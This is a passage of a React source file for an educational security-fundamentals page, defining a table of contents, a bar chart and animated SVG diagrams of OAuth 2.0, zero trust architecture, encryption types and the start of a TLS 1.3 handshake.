import React, { useState, useEffect } from 'react';
import { Link } from 'react-router-dom';
import { motion } from 'framer-motion';
import AnimatedSection from '../components/AnimatedSection';

const tocItems = [
  { id: 'summary', label: 'Summary' },
  { id: 'cia-triad', label: 'CIA Triad' },
  { id: 'authentication-methods', label: 'Authentication Methods' },
  { id: 'authorization-models', label: 'Authorization Models' },
  { id: 'cryptography-basics', label: 'Cryptography Basics' },
  { id: 'tls-mtls', label: 'TLS & mTLS' },
  { id: 'owasp-top-10', label: 'OWASP Top 10' },
  { id: 'injection-attacks', label: 'Injection Attacks' },
  { id: 'secure-coding', label: 'Secure Coding Practices' },
  { id: 'secrets-management', label: 'Secrets Management' },
  { id: 'zero-trust', label: 'Zero Trust Architecture' },
  { id: 'api-security', label: 'API Security' },
  { id: 'container-supply-chain', label: 'Container & Supply Chain' },
  { id: 'security-monitoring', label: 'Security Monitoring & IR' },
  { id: 'interview-questions', label: 'Interview Questions' },
  { id: 'references', label: 'References' },
];

/* ─── BarChart Component ─── */
function BarChart({ data, title, maxValue, unit = '', color = '#3b82f6' }) {
  return (
    <div style={{ marginBottom: 24 }}>
      {title && <div style={{ fontSize: '0.85rem', fontWeight: 600, color: '#e2e8f0', marginBottom: 12 }}>{title}</div>}
      {data.map((item, i) => (
        <div key={i} style={{ display: 'flex', alignItems: 'center', gap: 12, marginBottom: 8 }}>
          <div style={{ width: 160, fontSize: '0.78rem', color: '#94a3b8', textAlign: 'right', flexShrink: 0 }}>{item.label}</div>
          <div style={{ flex: 1, background: '#1e293b', borderRadius: 4, height: 22, position: 'relative', overflow: 'hidden' }}>
            <motion.div
              style={{ height: '100%', background: item.color || color, borderRadius: 4 }}
              initial={{ width: 0 }}
              whileInView={{ width: `${(item.value / maxValue) * 100}%` }}
              transition={{ duration: 0.8, delay: i * 0.1 }}
              viewport={{ once: true }}
            />
            <span style={{ position: 'absolute', right: 8, top: 2, fontSize: '0.72rem', fontWeight: 600, color: '#e2e8f0' }}>
              {item.value}{unit}
            </span>
          </div>
        </div>
      ))}
    </div>
  );
}

/* ─── OAuth 2.0 Authorization Code Flow Diagram ─── */
function OAuthFlowDiagram() {
  const [hoveredBlock, setHoveredBlock] = useState(null);

  const boxStyle = (id, fill) => ({
    rx: 8,
    fill: hoveredBlock === id ? fill : `${fill}bb`,
    stroke: hoveredBlock === id ? '#fff' : fill,
    strokeWidth: hoveredBlock === id ? 2.5 : 1.5,
    cursor: 'pointer',
    transition: 'all 0.3s ease',
  });

  return (
    <div className="diagram-container">
      <div className="diagram-container__title">OAuth 2.0 Authorization Code Flow</div>
      <svg viewBox="0 0 800 420" style={{ width: '100%', maxWidth: 800 }}>
        <defs>
          <marker id="oauth-arrow" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#94a3b8" />
          </marker>
          <marker id="oauth-arrow-green" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#10b981" />
          </marker>
        </defs>

        {/* User / Browser */}
        <motion.rect {...boxStyle('user', '#3b82f6')} x={20} y={30} width={140} height={55}
          onMouseEnter={() => setHoveredBlock('user')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0 }} viewport={{ once: true }} />
        <text x={90} y={57} textAnchor="middle" fill="#fff" fontSize={12} fontWeight={700}>User / Browser</text>
        <text x={90} y={73} textAnchor="middle" fill="#dbeafe" fontSize={9}>Resource Owner</text>

        {/* Client App */}
        <motion.rect {...boxStyle('client', '#8b5cf6')} x={320} y={30} width={160} height={55}
          onMouseEnter={() => setHoveredBlock('client')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.15 }} viewport={{ once: true }} />
        <text x={400} y={57} textAnchor="middle" fill="#fff" fontSize={12} fontWeight={700}>Client Application</text>
        <text x={400} y={73} textAnchor="middle" fill="#e2e8f0" fontSize={9}>Backend Server</text>

        {/* Auth Server */}
        <motion.rect {...boxStyle('auth', '#f59e0b')} x={620} y={30} width={150} height={55}
          onMouseEnter={() => setHoveredBlock('auth')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.3 }} viewport={{ once: true }} />
        <text x={695} y={57} textAnchor="middle" fill="#fff" fontSize={12} fontWeight={700}>Auth Server</text>
        <text x={695} y={73} textAnchor="middle" fill="#fef3c7" fontSize={9}>Identity Provider</text>

        {/* Resource Server */}
        <motion.rect {...boxStyle('resource', '#10b981')} x={320} y={340} width={160} height={55}
          onMouseEnter={() => setHoveredBlock('resource')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.45 }} viewport={{ once: true }} />
        <text x={400} y={367} textAnchor="middle" fill="#fff" fontSize={12} fontWeight={700}>Resource Server</text>
        <text x={400} y={383} textAnchor="middle" fill="#d1fae5" fontSize={9}>Protected API</text>

        {/* Step 1: User clicks login */}
        <motion.line x1={160} y1={50} x2={320} y2={50} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#oauth-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.2, duration: 0.5 }} viewport={{ once: true }} />
        <text x={240} y={43} textAnchor="middle" fill="#94a3b8" fontSize={9} fontWeight={600}>1. Login Request</text>

        {/* Step 2: Redirect to auth server */}
        <motion.line x1={480} y1={57} x2={620} y2={57} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#oauth-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.4, duration: 0.5 }} viewport={{ once: true }} />
        <text x={550} y={50} textAnchor="middle" fill="#94a3b8" fontSize={9} fontWeight={600}>2. Redirect + PKCE</text>

        {/* Step 3: User authenticates */}
        <motion.path d="M 695 85 C 695 140, 130 140, 90 85"
          fill="none" stroke="#f59e0b" strokeWidth={2} strokeDasharray="6 3" markerEnd="url(#oauth-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.6, duration: 0.8 }} viewport={{ once: true }} />
        <text x={390} y={130} textAnchor="middle" fill="#f59e0b" fontSize={9} fontWeight={600}>3. User Authenticates + Consent</text>

        {/* Step 4: Auth code callback */}
        <motion.line x1={90} y1={85} x2={90} y2={200} stroke="#94a3b8" strokeWidth={1.5}
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.8, duration: 0.3 }} viewport={{ once: true }} />
        <motion.line x1={90} y1={200} x2={320} y2={200} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#oauth-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.9, duration: 0.4 }} viewport={{ once: true }} />
        <text x={200} y={193} textAnchor="middle" fill="#94a3b8" fontSize={9} fontWeight={600}>4. Auth Code</text>

        {/* Step 5: Exchange code for tokens */}
        <motion.line x1={480} y1={200} x2={620} y2={200} stroke="#f59e0b" strokeWidth={2} markerEnd="url(#oauth-arrow)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.0, duration: 0.4 }} viewport={{ once: true }} />
        <text x={550} y={193} textAnchor="middle" fill="#f59e0b" fontSize={9} fontWeight={600}>5. Code + Secret</text>

        {/* Step 6: Tokens returned */}
        <motion.line x1={620} y1={220} x2={480} y2={220} stroke="#10b981" strokeWidth={2} markerEnd="url(#oauth-arrow-green)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.2, duration: 0.4 }} viewport={{ once: true }} />
        <text x={550} y={237} textAnchor="middle" fill="#10b981" fontSize={9} fontWeight={600}>6. Access + Refresh Tokens</text>

        {/* Step 7: API call with token */}
        <motion.line x1={400} y1={260} x2={400} y2={340} stroke="#10b981" strokeWidth={2} markerEnd="url(#oauth-arrow-green)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.4, duration: 0.4 }} viewport={{ once: true }} />
        <text x={440} y={300} textAnchor="middle" fill="#10b981" fontSize={9} fontWeight={600}>7. API + Bearer Token</text>

        {/* Token validation arrow */}
        <motion.path d="M 480 370 C 580 370, 620 280, 695 260"
          fill="none" stroke="#64748b" strokeWidth={1.5} strokeDasharray="5 3"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 1.5, duration: 0.5 }} viewport={{ once: true }} />
        <text x={610} y={330} textAnchor="middle" fill="#64748b" fontSize={8}>Token Validation</text>

        {/* PKCE box */}
        <motion.rect x={560} y={100} width={100} height={30} rx={6}
          fill="#1e293b" stroke="#64748b" strokeWidth={1}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.5 }} viewport={{ once: true }} />
        <text x={610} y={119} textAnchor="middle" fill="#94a3b8" fontSize={9}>PKCE Challenge</text>
      </svg>
    </div>
  );
}

/* ─── Zero Trust Architecture Diagram ─── */
function ZeroTrustDiagram() {
  const [hoveredBlock, setHoveredBlock] = useState(null);

  const boxStyle = (id, fill) => ({
    rx: 8,
    fill: hoveredBlock === id ? fill : `${fill}bb`,
    stroke: hoveredBlock === id ? '#fff' : fill,
    strokeWidth: hoveredBlock === id ? 2.5 : 1.5,
    cursor: 'pointer',
    transition: 'all 0.3s ease',
  });

  return (
    <div className="diagram-container">
      <div className="diagram-container__title">Zero Trust Architecture - Never Trust, Always Verify</div>
      <svg viewBox="0 0 760 440" style={{ width: '100%', maxWidth: 760 }}>
        <defs>
          <marker id="zt-arrow" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#94a3b8" />
          </marker>
        </defs>

        {/* Title banner */}
        <rect x={220} y={5} width={320} height={28} rx={6} fill="#1e293b" stroke="#ef4444" strokeWidth={1.5} />
        <text x={380} y={24} textAnchor="middle" fill="#ef4444" fontSize={12} fontWeight={700}>ZERO TRUST: Never Trust, Always Verify</text>

        {/* Users / Devices */}
        <motion.rect {...boxStyle('users', '#3b82f6')} x={20} y={80} width={120} height={50}
          onMouseEnter={() => setHoveredBlock('users')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0 }} viewport={{ once: true }} />
        <text x={80} y={105} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Users</text>
        <text x={80} y={120} textAnchor="middle" fill="#dbeafe" fontSize={9}>Any Location</text>

        <motion.rect {...boxStyle('devices', '#3b82f6')} x={20} y={150} width={120} height={50}
          onMouseEnter={() => setHoveredBlock('devices')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.1 }} viewport={{ once: true }} />
        <text x={80} y={175} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Devices</text>
        <text x={80} y={190} textAnchor="middle" fill="#dbeafe" fontSize={9}>Managed / BYOD</text>

        <motion.rect {...boxStyle('apps', '#3b82f6')} x={20} y={220} width={120} height={50}
          onMouseEnter={() => setHoveredBlock('apps')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.2 }} viewport={{ once: true }} />
        <text x={80} y={245} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Applications</text>
        <text x={80} y={260} textAnchor="middle" fill="#dbeafe" fontSize={9}>SaaS / Internal</text>

        {/* Identity Verification */}
        <motion.rect {...boxStyle('identity', '#f59e0b')} x={200} y={120} width={140} height={60}
          onMouseEnter={() => setHoveredBlock('identity')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.3 }} viewport={{ once: true }} />
        <text x={270} y={147} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Identity</text>
        <text x={270} y={162} textAnchor="middle" fill="#fef3c7" fontSize={9}>MFA + Context</text>
        <text x={270} y={174} textAnchor="middle" fill="#fef3c7" fontSize={9}>Verification</text>

        {/* Policy Engine */}
        <motion.rect {...boxStyle('policy', '#ef4444')} x={200} y={210} width={140} height={60}
          onMouseEnter={() => setHoveredBlock('policy')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.4 }} viewport={{ once: true }} />
        <text x={270} y={237} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Policy Engine</text>
        <text x={270} y={252} textAnchor="middle" fill="#fecaca" fontSize={9}>Risk-Based Access</text>
        <text x={270} y={264} textAnchor="middle" fill="#fecaca" fontSize={9}>Least Privilege</text>

        {/* Microsegmentation */}
        <motion.rect {...boxStyle('micro', '#8b5cf6')} x={400} y={100} width={150} height={55}
          onMouseEnter={() => setHoveredBlock('micro')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.5 }} viewport={{ once: true }} />
        <text x={475} y={127} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Microsegmentation</text>
        <text x={475} y={143} textAnchor="middle" fill="#e2e8f0" fontSize={9}>Network Isolation</text>

        {/* Continuous Monitoring */}
        <motion.rect {...boxStyle('monitor', '#06b6d4')} x={400} y={180} width={150} height={55}
          onMouseEnter={() => setHoveredBlock('monitor')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.6 }} viewport={{ once: true }} />
        <text x={475} y={207} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Continuous</text>
        <text x={475} y={223} textAnchor="middle" fill="#e2e8f0" fontSize={9}>Monitoring & Analytics</text>

        {/* Encryption */}
        <motion.rect {...boxStyle('encrypt', '#10b981')} x={400} y={260} width={150} height={55}
          onMouseEnter={() => setHoveredBlock('encrypt')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.7 }} viewport={{ once: true }} />
        <text x={475} y={287} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Encryption</text>
        <text x={475} y={303} textAnchor="middle" fill="#d1fae5" fontSize={9}>Data in Transit & Rest</text>

        {/* Protected Resources */}
        <motion.rect {...boxStyle('resources', '#10b981')} x={610} y={140} width={130} height={50}
          onMouseEnter={() => setHoveredBlock('resources')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.8 }} viewport={{ once: true }} />
        <text x={675} y={165} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Protected</text>
        <text x={675} y={180} textAnchor="middle" fill="#d1fae5" fontSize={9}>Resources</text>

        <motion.rect {...boxStyle('data', '#10b981')} x={610} y={210} width={130} height={50}
          onMouseEnter={() => setHoveredBlock('data')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.85 }} viewport={{ once: true }} />
        <text x={675} y={235} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={700}>Sensitive Data</text>
        <text x={675} y={250} textAnchor="middle" fill="#d1fae5" fontSize={9}>Classified / PII</text>

        {/* Arrows */}
        <line x1={140} y1={105} x2={200} y2={140} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={140} y1={175} x2={200} y2={160} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={140} y1={245} x2={200} y2={240} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={340} y1={150} x2={400} y2={130} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={340} y1={240} x2={400} y2={210} stroke="#94a3b8" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={550} y1={130} x2={610} y2={155} stroke="#10b981" strokeWidth={2} markerEnd="url(#zt-arrow)" />
        <line x1={550} y1={210} x2={610} y2={230} stroke="#10b981" strokeWidth={2} markerEnd="url(#zt-arrow)" />

        {/* Principles at bottom */}
        <rect x={40} y={340} width={680} height={80} rx={8} fill="#0f172a" stroke="#334155" strokeWidth={1} />
        <text x={380} y={362} textAnchor="middle" fill="#f59e0b" fontSize={11} fontWeight={700}>Zero Trust Principles</text>
        <text x={140} y={385} textAnchor="middle" fill="#94a3b8" fontSize={9}>Verify Explicitly</text>
        <text x={310} y={385} textAnchor="middle" fill="#94a3b8" fontSize={9}>Least Privilege Access</text>
        <text x={490} y={385} textAnchor="middle" fill="#94a3b8" fontSize={9}>Assume Breach</text>
        <text x={640} y={385} textAnchor="middle" fill="#94a3b8" fontSize={9}>Log Everything</text>
        <text x={140} y={405} textAnchor="middle" fill="#64748b" fontSize={8}>Every request authenticated</text>
        <text x={310} y={405} textAnchor="middle" fill="#64748b" fontSize={8}>JIT / JEA access</text>
        <text x={490} y={405} textAnchor="middle" fill="#64748b" fontSize={8}>Blast radius minimization</text>
        <text x={640} y={405} textAnchor="middle" fill="#64748b" fontSize={8}>SIEM / SOC / Analytics</text>
      </svg>
    </div>
  );
}

/* ─── Encryption Types Diagram ─── */
function EncryptionTypesDiagram() {
  const [hoveredBlock, setHoveredBlock] = useState(null);

  const boxStyle = (id, fill) => ({
    rx: 8,
    fill: hoveredBlock === id ? fill : `${fill}bb`,
    stroke: hoveredBlock === id ? '#fff' : fill,
    strokeWidth: hoveredBlock === id ? 2.5 : 1.5,
    cursor: 'pointer',
    transition: 'all 0.3s ease',
  });

  return (
    <div className="diagram-container">
      <div className="diagram-container__title">Symmetric vs Asymmetric Encryption</div>
      <svg viewBox="0 0 800 380" style={{ width: '100%', maxWidth: 800 }}>
        <defs>
          <marker id="enc-arrow" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#94a3b8" />
          </marker>
        </defs>

        {/* Symmetric Side */}
        <rect x={10} y={10} width={370} height={350} rx={10} fill="#0f172a" stroke="#3b82f6" strokeWidth={1.5} strokeDasharray="6 3" />
        <text x={195} y={35} textAnchor="middle" fill="#3b82f6" fontSize={14} fontWeight={700}>Symmetric Encryption</text>
        <text x={195} y={52} textAnchor="middle" fill="#64748b" fontSize={10}>Same key for encrypt and decrypt</text>

        {/* Plaintext */}
        <motion.rect {...boxStyle('s-plain', '#64748b')} x={30} y={80} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('s-plain')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.1 }} viewport={{ once: true }} />
        <text x={80} y={105} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Plaintext</text>

        {/* Shared Key (top) */}
        <motion.rect {...boxStyle('s-key', '#f59e0b')} x={155} y={70} width={80} height={35}
          onMouseEnter={() => setHoveredBlock('s-key')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.2 }} viewport={{ once: true }} />
        <text x={195} y={92} textAnchor="middle" fill="#fff" fontSize={10} fontWeight={700}>Shared Key</text>

        {/* Encrypt */}
        <motion.rect {...boxStyle('s-encrypt', '#3b82f6')} x={155} y={120} width={80} height={40}
          onMouseEnter={() => setHoveredBlock('s-encrypt')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.3 }} viewport={{ once: true }} />
        <text x={195} y={145} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Encrypt</text>

        {/* Ciphertext */}
        <motion.rect {...boxStyle('s-cipher', '#ef4444')} x={145} y={180} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('s-cipher')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.4 }} viewport={{ once: true }} />
        <text x={195} y={205} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Ciphertext</text>

        {/* Decrypt */}
        <motion.rect {...boxStyle('s-decrypt', '#3b82f6')} x={155} y={240} width={80} height={40}
          onMouseEnter={() => setHoveredBlock('s-decrypt')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.5 }} viewport={{ once: true }} />
        <text x={195} y={265} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Decrypt</text>

        {/* Shared Key (bottom) */}
        <motion.rect {...boxStyle('s-key2', '#f59e0b')} x={260} y={245} width={80} height={30}
          onMouseEnter={() => setHoveredBlock('s-key2')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.55 }} viewport={{ once: true }} />
        <text x={300} y={265} textAnchor="middle" fill="#fff" fontSize={9} fontWeight={600}>Same Key</text>

        {/* Recovered Plaintext */}
        <motion.rect {...boxStyle('s-recovered', '#10b981')} x={145} y={300} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('s-recovered')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.6 }} viewport={{ once: true }} />
        <text x={195} y={325} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Plaintext</text>

        {/* Symmetric arrows */}
        <line x1={130} y1={100} x2={155} y2={135} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={195} y1={105} x2={195} y2={120} stroke="#f59e0b" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={195} y1={160} x2={195} y2={180} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={195} y1={220} x2={195} y2={240} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={195} y1={280} x2={195} y2={300} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={260} y1={260} x2={235} y2={260} stroke="#f59e0b" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />

        <text x={195} y={355} textAnchor="middle" fill="#64748b" fontSize={9}>AES-256, ChaCha20</text>

        {/* Asymmetric Side */}
        <rect x={420} y={10} width={370} height={350} rx={10} fill="#0f172a" stroke="#8b5cf6" strokeWidth={1.5} strokeDasharray="6 3" />
        <text x={605} y={35} textAnchor="middle" fill="#8b5cf6" fontSize={14} fontWeight={700}>Asymmetric Encryption</text>
        <text x={605} y={52} textAnchor="middle" fill="#64748b" fontSize={10}>Public key encrypts, private key decrypts</text>

        {/* Plaintext */}
        <motion.rect {...boxStyle('a-plain', '#64748b')} x={440} y={80} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('a-plain')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.15 }} viewport={{ once: true }} />
        <text x={490} y={105} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Plaintext</text>

        {/* Public Key */}
        <motion.rect {...boxStyle('a-pubkey', '#10b981')} x={565} y={70} width={80} height={35}
          onMouseEnter={() => setHoveredBlock('a-pubkey')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.25 }} viewport={{ once: true }} />
        <text x={605} y={92} textAnchor="middle" fill="#fff" fontSize={10} fontWeight={700}>Public Key</text>

        {/* Encrypt */}
        <motion.rect {...boxStyle('a-encrypt', '#8b5cf6')} x={565} y={120} width={80} height={40}
          onMouseEnter={() => setHoveredBlock('a-encrypt')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.35 }} viewport={{ once: true }} />
        <text x={605} y={145} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Encrypt</text>

        {/* Ciphertext */}
        <motion.rect {...boxStyle('a-cipher', '#ef4444')} x={555} y={180} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('a-cipher')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.45 }} viewport={{ once: true }} />
        <text x={605} y={205} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Ciphertext</text>

        {/* Decrypt */}
        <motion.rect {...boxStyle('a-decrypt', '#8b5cf6')} x={565} y={240} width={80} height={40}
          onMouseEnter={() => setHoveredBlock('a-decrypt')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.55 }} viewport={{ once: true }} />
        <text x={605} y={265} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Decrypt</text>

        {/* Private Key */}
        <motion.rect {...boxStyle('a-privkey', '#ef4444')} x={670} y={245} width={80} height={30}
          onMouseEnter={() => setHoveredBlock('a-privkey')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.6 }} viewport={{ once: true }} />
        <text x={710} y={265} textAnchor="middle" fill="#fff" fontSize={9} fontWeight={600}>Private Key</text>

        {/* Recovered Plaintext */}
        <motion.rect {...boxStyle('a-recovered', '#10b981')} x={555} y={300} width={100} height={40}
          onMouseEnter={() => setHoveredBlock('a-recovered')} onMouseLeave={() => setHoveredBlock(null)}
          initial={{ scale: 0 }} whileInView={{ scale: 1 }} transition={{ delay: 0.65 }} viewport={{ once: true }} />
        <text x={605} y={325} textAnchor="middle" fill="#fff" fontSize={11} fontWeight={600}>Plaintext</text>

        {/* Asymmetric arrows */}
        <line x1={540} y1={100} x2={565} y2={135} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={605} y1={105} x2={605} y2={120} stroke="#10b981" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={605} y1={160} x2={605} y2={180} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={605} y1={220} x2={605} y2={240} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={605} y1={280} x2={605} y2={300} stroke="#94a3b8" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />
        <line x1={670} y1={260} x2={645} y2={260} stroke="#ef4444" strokeWidth={1.5} markerEnd="url(#enc-arrow)" />

        <text x={605} y={355} textAnchor="middle" fill="#64748b" fontSize={9}>RSA-2048, ECC P-256</text>
      </svg>
    </div>
  );
}

/* ─── TLS Handshake Diagram ─── */
function TLSHandshakeDiagram() {
  const [hoveredStep, setHoveredStep] = useState(null);

  return (
    <div className="diagram-container">
      <div className="diagram-container__title">TLS 1.3 Handshake (1-RTT)</div>
      <svg viewBox="0 0 700 500" style={{ width: '100%', maxWidth: 700 }}>
        <defs>
          <marker id="tls-arrow" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#94a3b8" />
          </marker>
          <marker id="tls-arrow-blue" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#3b82f6" />
          </marker>
          <marker id="tls-arrow-green" markerWidth="8" markerHeight="6" refX="8" refY="3" orient="auto">
            <polygon points="0 0, 8 3, 0 6" fill="#10b981" />
          </marker>
        </defs>

        {/* Client column */}
        <motion.rect x={50} y={20} width={130} height={40} rx={8}
          fill={hoveredStep === 'client' ? '#3b82f6' : '#3b82f6aa'}
          stroke={hoveredStep === 'client' ? '#fff' : '#3b82f6'} strokeWidth={2}
          cursor="pointer"
          onMouseEnter={() => setHoveredStep('client')} onMouseLeave={() => setHoveredStep(null)}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0 }} viewport={{ once: true }}
        />
        <text x={115} y={45} textAnchor="middle" fill="#fff" fontSize={13} fontWeight={700}>Client</text>
        <line x1={115} y1={60} x2={115} y2={470} stroke="#334155" strokeWidth={2} strokeDasharray="4 4" />

        {/* Server column */}
        <motion.rect x={520} y={20} width={130} height={40} rx={8}
          fill={hoveredStep === 'server' ? '#8b5cf6' : '#8b5cf6aa'}
          stroke={hoveredStep === 'server' ? '#fff' : '#8b5cf6'} strokeWidth={2}
          cursor="pointer"
          onMouseEnter={() => setHoveredStep('server')} onMouseLeave={() => setHoveredStep(null)}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.1 }} viewport={{ once: true }}
        />
        <text x={585} y={45} textAnchor="middle" fill="#fff" fontSize={13} fontWeight={700}>Server</text>
        <line x1={585} y1={60} x2={585} y2={470} stroke="#334155" strokeWidth={2} strokeDasharray="4 4" />

        {/* Step 1: ClientHello */}
        <motion.line x1={115} y1={100} x2={585} y2={130} stroke="#3b82f6" strokeWidth={2} markerEnd="url(#tls-arrow-blue)"
          initial={{ pathLength: 0 }} whileInView={{ pathLength: 1 }} transition={{ delay: 0.2, duration: 0.5 }} viewport={{ once: true }} />
        <motion.rect x={200} y={90} width={280} height={35} rx={6}
          fill={hoveredStep === 'hello' ? '#1e3a5f' : '#1e293b'}
          stroke="#3b82f6" strokeWidth={1} cursor="pointer"
          onMouseEnter={() => setHoveredStep('hello')} onMouseLeave={() => setHoveredStep(null)}
          initial={{ opacity: 0 }} whileInView={{ opacity: 1 }} transition={{ delay: 0.2 }} viewport={{ once: true }} />
